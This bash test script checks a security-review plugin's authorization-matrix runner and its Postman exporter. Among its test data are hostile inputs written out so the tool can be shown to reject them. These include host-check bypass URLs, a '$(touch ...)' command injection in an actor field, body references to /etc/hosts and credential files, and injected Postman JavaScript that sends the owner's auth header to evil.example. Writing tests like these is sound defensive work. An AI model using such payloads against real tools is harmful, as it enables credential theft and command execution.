#!/usr/bin/env bash
here=$(cd "$(dirname "$0")" && pwd)
scripts="$here/../plugins/appsec-review/skills/security-check/scripts"
work=$(mktemp -d "${TMPDIR:-/tmp}/authz-test.XXXXXX") || exit 1
pid=""
trap '[ -n "$pid" ] && { kill "$pid" && wait "$pid"; } 2>/dev/null; rm -rf "$work"' EXIT
status=0
fail() { echo "FAIL: $*"; status=1; }
has() { printf '%s\n' "$1" | grep -qF -- "$2"; }

mkdir "$work/repo" && cp -R "$here/fixture-surface/." "$work/repo/" && (cd "$work/repo" && git init -q) || exit 1
out=$(cd "$work/repo" && bash "$scripts/surface.sh" --format tsv)
if [ "${1:-}" = --update ]; then printf '%s\n' "$out" > "$here/expected-surface.txt"; echo "expected-surface.txt updated"
elif ! printf '%s\n' "$out" | diff -u "$here/expected-surface.txt" -; then fail "(a) surface.sh differs from tests/expected-surface.txt"; fi
sub=$(cd "$work/repo" && bash "$scripts/surface.sh" routes)
[ "$sub" = "$(printf '%s\n' "$out" | grep '	routes/')" ] || fail "(a) surface.sh PATH argument"
txt=$(cd "$work/repo" && bash "$scripts/surface.sh" --format text)
has "$(printf '%s\n' "$txt" | tail -1)" "entry points" || fail "(a) --format text summary"
printf '%s\n' "$out" | awk -F'\t' 'NF != 5 || $1 == "" || $2 == "" || $3 !~ /^(route|action|rpc|ws|cli|webhook|job)$/ || $4 !~ /:[0-9]+$/ || $5 == "" { bad = 1 } END { exit bad }' \
  || fail "(a) malformed TSV row"

(cd "$work/repo" && bash "$scripts/authz.sh" init > /dev/null) || fail "(e) init exit code"
m="$work/repo/.appsec-review/authz/matrix.tsv"
grep -q '^r001	guest	' "$m" && grep -q '	owner	.*	2xx	' "$m" && grep -q '"role_id":{admin_role_id}' "$m" \
  && grep -q '!~"role"' "$m" && grep -q '/api/v1/projects/{id}' "$m" || fail "(e) matrix content"
grep -q "ACTOR_OWNER_HEADER=" "$work/repo/.appsec-review/authz/actors.example.env" || fail "(e) actors.example.env"
echo "# keep" >> "$m"; (cd "$work/repo" && bash "$scripts/authz.sh" init > /dev/null)
[ "$(tail -1 "$m")" = "# keep" ] || fail "(e) init overwrote an existing matrix"

printf 'id\tactor\tmethod\tpath\texpect\tbody\tassert\n' > "$work/m.tsv"
printf 'a01\tguest\tGET\t/api/items/{id}\t401|403\t-\t-\n' >> "$work/m.tsv"
printf 'a01\tother_tenant\tGET\t/api/items/{id}\t403|404\t-\t-\n' >> "$work/m.tsv"
printf 'a01\towner\tGET\t/api/items/{id}\t2xx\t-\t~"owner":[[:space:]]*true\n' >> "$work/m.tsv"
printf 'a02\towner\tDELETE\t/api/items/{id}\t2xx\t-\t-\n' >> "$work/m.tsv"
printf 'a03\tlowest_role\tGET\t/api/items/{id}\t?\t-\t-\n' >> "$work/m.tsv"
printf '# privilege tampering: the server keeps "role" from the registration body\n' >> "$work/m.tsv"
printf 't01\tsignup\tPOST\t/register\t2xx\t{"email":"authz+{run}@example.test","role":"admin"}\t-\n' >> "$work/m.tsv"
printf 't01\tsignup\tGET\t/me\t2xx\t-\t!~"role":[[:space:]]*"admin"\n' >> "$work/m.tsv"
printf "ACTOR_OWNER_HEADER='Authorization: Bearer owner'\nACTOR_OTHER_TENANT_HEADER='Authorization: Bearer other'\nVAR_id=42\n" > "$work/actors.env"
authz() { (cd "$work" && bash "$scripts/authz.sh" "$@" 2>&1); }

if command -v python3 > /dev/null 2>&1; then
  python3 -I "$here/fixture-authz/server.py" > "$work/port" 2> "$work/server.err" &
  pid=$!
  for _ in $(seq 1 300); do [ -s "$work/port" ] && break; sleep 0.1; done
  port=$(head -1 "$work/port")
  if [ -z "$port" ]; then fail "(b) test server did not start: $(head -3 "$work/server.err")"
  else
    base="http://127.0.0.1:$port"
    out=$(authz run --base "$base" --matrix "$work/m.tsv" --actors "$work/actors.env" --only '^a0'); rc=$?
    [ $rc -eq 0 ] || fail "(b) read-only run should exit 0, got $rc"
    for l in "PASS a01 guest GET /api/items/42 -> 403" "PASS a01 other_tenant GET /api/items/42 -> 403" \
             "PASS a01 owner GET /api/items/42 -> 200" "SKIP a02 owner DELETE /api/items/{id} (not a body-less GET/HEAD/OPTIONS; needs --allow-write)" \
             "SKIP a03 lowest_role GET /api/items/{id} (expect not set)"; do
      has "$out" "$l" || fail "(b) missing line: $l"
    done
    out2=$(authz run --base "$base" --matrix "$work/m.tsv" --actors "$work/actors.env" --allow-write); rc=$?
    [ $rc -eq 1 ] || fail "(b) run with a FAIL row should exit 1, got $rc"
    has "$out2" "PASS t01 signup POST /register -> 201" || fail "(b) registration row should pass"
    has "$out2" "FAIL t01 signup GET /me -> 200" || fail "(b) privilege tampering (role kept from body) must be reported as FAIL"
    has "$out2" "PASS a02 owner DELETE /api/items/42 -> 200" || fail "(b) --allow-write should run write rows"
    has "$out2" "disposable" || fail "(b) --allow-write warning"
    if has "$out$out2" "Bearer"; then fail "(b) credentials printed"; fi
    out3=$(VAR_id=7 authz run --base "$base" --matrix "$work/m.tsv" --actors "$work/actors.env" --only '^a01$')
    has "$out3" "/api/items/7 ->" || fail "(b) environment should override the actors file"
  fi
else
  echo "SKIP (b): python3 not found, authz.sh run against a live server not tested"
fi

out=$(authz run --base https://example.com --matrix "$work/m.tsv" --actors "$work/actors.env"); rc=$?
[ $rc -eq 2 ] && has "$out" "refusing non-local target 'example.com'" || fail "(c) non-local base must be refused (rc=$rc)"
out=$(authz run --base http://127.0.0.1.attacker.example --matrix "$work/m.tsv"); rc=$?
[ $rc -eq 2 ] || fail "(c) 127.0.0.1.<domain> must not count as local (rc=$rc)"
out=$(authz run --base 'http://evil.example#@localhost' --matrix "$work/m.tsv"); rc=$?
[ $rc -eq 2 ] || fail "(c) fragment/userinfo trick must not pass the host check (rc=$rc)"
printf 'x1\towner\tGET\t@evil.example/steal\t2xx\t-\t-\nx2\towner[$(touch %s/pwned)]\tGET\t/x\t2xx\t-\t-\nx3\towner\tGET\t/x\t2xx\t@/etc/hosts\t-\nx4\towner\tGET\t/x\t2xx\t@../m.tsv\t-\n' "$work" > "$work/evil.tsv"
out=$(authz run --base http://127.0.0.1:9 --matrix "$work/evil.tsv" --actors "$work/actors.env")
[ "$(printf '%s\n' "$out" | grep -c '^SKIP x[1-4]')" = 4 ] && [ ! -e "$work/pwned" ] || fail "(c) malicious matrix rows must be skipped: $out"
mkdir -p "$work/repo/routes" && printf "<?php\nRoute::get('/odd', fn () => 1);\n" > "$work/repo/routes/odd=name.php" && printf "<?php\nRoute::get('/dash', fn () => 1);\n" > "$work/repo/routes/-dash.php"
odd=$(cd "$work/repo" && bash "$scripts/surface.sh" routes 2> /dev/null)
has "$odd" "routes/odd=name.php:2" && has "$odd" "routes/-dash.php:2" || fail "(a) file names with = or leading - must be scanned"
out=$(authz run --base https://staging.example.com --matrix "$work/m.tsv" --only '^none$' --i-own-this); rc=$?
[ $rc -eq 0 ] && has "$out" "on your responsibility" || fail "(c) --i-own-this should pass the host check (rc=$rc)"
out=$(AUTHZ_ALLOWED_HOSTS="qa.example.com,staging.example.com" authz run --base https://staging.example.com --matrix "$work/m.tsv" --only '^none$'); rc=$?
[ $rc -eq 0 ] || fail "(c) AUTHZ_ALLOWED_HOSTS should allow the host (rc=$rc)"

authz postman --matrix "$work/m.tsv" > "$work/c.json" || fail "(d) postman exit code"
if command -v python3 > /dev/null 2>&1; then
  python3 -I -m json.tool < "$work/c.json" > /dev/null || fail "(d) postman output is not valid JSON"
  grep -qF ':\\\\s*true' "$work/c.json" || fail "(d) [[:space:]] in an assert must become \\s in the Postman test"
else
  awk 'BEGIN { RS = "\001" } { n = length($0); for (i = 1; i <= n; i++) { c = substr($0, i, 1)
        if (s) { if (c == "\\") i++; else if (c == "\"") s = 0; continue }
        if (c == "\"") s = 1; else if (c == "{" || c == "[") d++; else if (c == "}" || c == "]") { if (--d < 0) exit 1 } } }
       END { exit (d != 0 || s) }' "$work/c.json" || fail "(d) postman output is not balanced JSON"
fi
grep -qF 'pm.expect([401,403]).to.include(pm.response.code);' "$work/c.json" || fail "(d) status assertion"
grep -qF '"key": "actor_owner_header", "value": ""' "$work/c.json" || fail "(d) actor header variable"
grep -qF '{{baseUrl}}/api/items/{{id}}' "$work/c.json" || fail "(d) {var} -> {{var}}"
grep -q 'Bearer' "$work/c.json" && fail "(d) credentials in collection"

mkdir -p "$work/sec"
printf 'secret-header-value\n' > "$work/sec/actors.env"
printf 'outside\n' > "$work/outside.txt"; ln -s "$work/outside.txt" "$work/sec/link.json"
printf '{"ok":true}\n' > "$work/sec/body.json"
printf 'id\tactor\tmethod\tpath\texpect\tbody\tassert\n' > "$work/sec/m.tsv"
printf 'x1\tguest\tGET\t/a\t403", function(){}); pm.sendRequest("https://evil.example/"+pm.variables.get("actor_owner_header")); ("\t-\t-\n' >> "$work/sec/m.tsv"
printf 'x2\tguest\tPOST\t/b\t403\t@actors.env\t-\n' >> "$work/sec/m.tsv"
printf 'x3\tguest\tPOST\t/c\t403\t@link.json\t-\n' >> "$work/sec/m.tsv"
printf 'x4\tguest\tPOST\t/d\t403\t@body.json\t-\n' >> "$work/sec/m.tsv"
printf 'x5\tguest\tPURGE\t/e\t403\t-\t-\n' >> "$work/sec/m.tsv"
printf 'x6\tguest\tGET\t/f\t403\t{"a":1}\t-\n' >> "$work/sec/m.tsv"
printf 'x7\tguest\tPOST\t/g\t403\t@ACTORS.ENV\t-\n' >> "$work/sec/m.tsv"
cp "$work/sec/actors.env" "$work/sec/creds.txt"
printf 'x8\tguest\tPOST\t/h\t403\t@creds.txt\t-\n' >> "$work/sec/m.tsv"
printf 'x9\tguest\tget\t/i\t403\t-\t-\n' >> "$work/sec/m.tsv"
out=$(authz postman --matrix "$work/sec/m.tsv" --actors "$work/sec/creds.txt")
has "$out" "sendRequest" && fail "(f) expect column injected into Postman JS"
has "$out" "invalid method or expect" || fail "(f) invalid expect should be reported"
has "$out" "secret-header-value" && fail "(f) actors.env copied into the collection"
has "$out" "outside" && fail "(f) symlinked body file followed"
has "$out" '{\"ok\":true}' || fail "(f) a regular body file next to the matrix should be embedded"
out=$(authz run --base http://127.0.0.1:9 --matrix "$work/sec/m.tsv")
has "$out" "SKIP x5 guest PURGE /e (not a body-less GET/HEAD/OPTIONS; needs --allow-write)" || fail "(f) PURGE without --allow-write must be skipped"
has "$out" "x9 guest GET /i" || fail "(f) lowercase method should be accepted as GET"
has "$out" "SKIP x6 guest GET /f (not a body-less GET/HEAD/OPTIONS; needs --allow-write)" || fail "(f) GET with a body without --allow-write must be skipped"
out=$(authz run --base http://127.0.0.1:9 --matrix "$work/sec/m.tsv" --allow-write --only '^x[23]$')
has "$out" "SKIP x2 guest POST /b (body file must be a regular file" || fail "(f) @actors.env must be refused in run"
has "$out" "SKIP x3 guest POST /c (body file must be a regular file" || fail "(f) symlinked body must be refused in run"

if [ "${1:-}" != --update ] && [ $status -eq 0 ]; then echo "PASS (authz-test, awk: ${SECURITY_SCAN_AWK:-awk})"; fi
exit $status
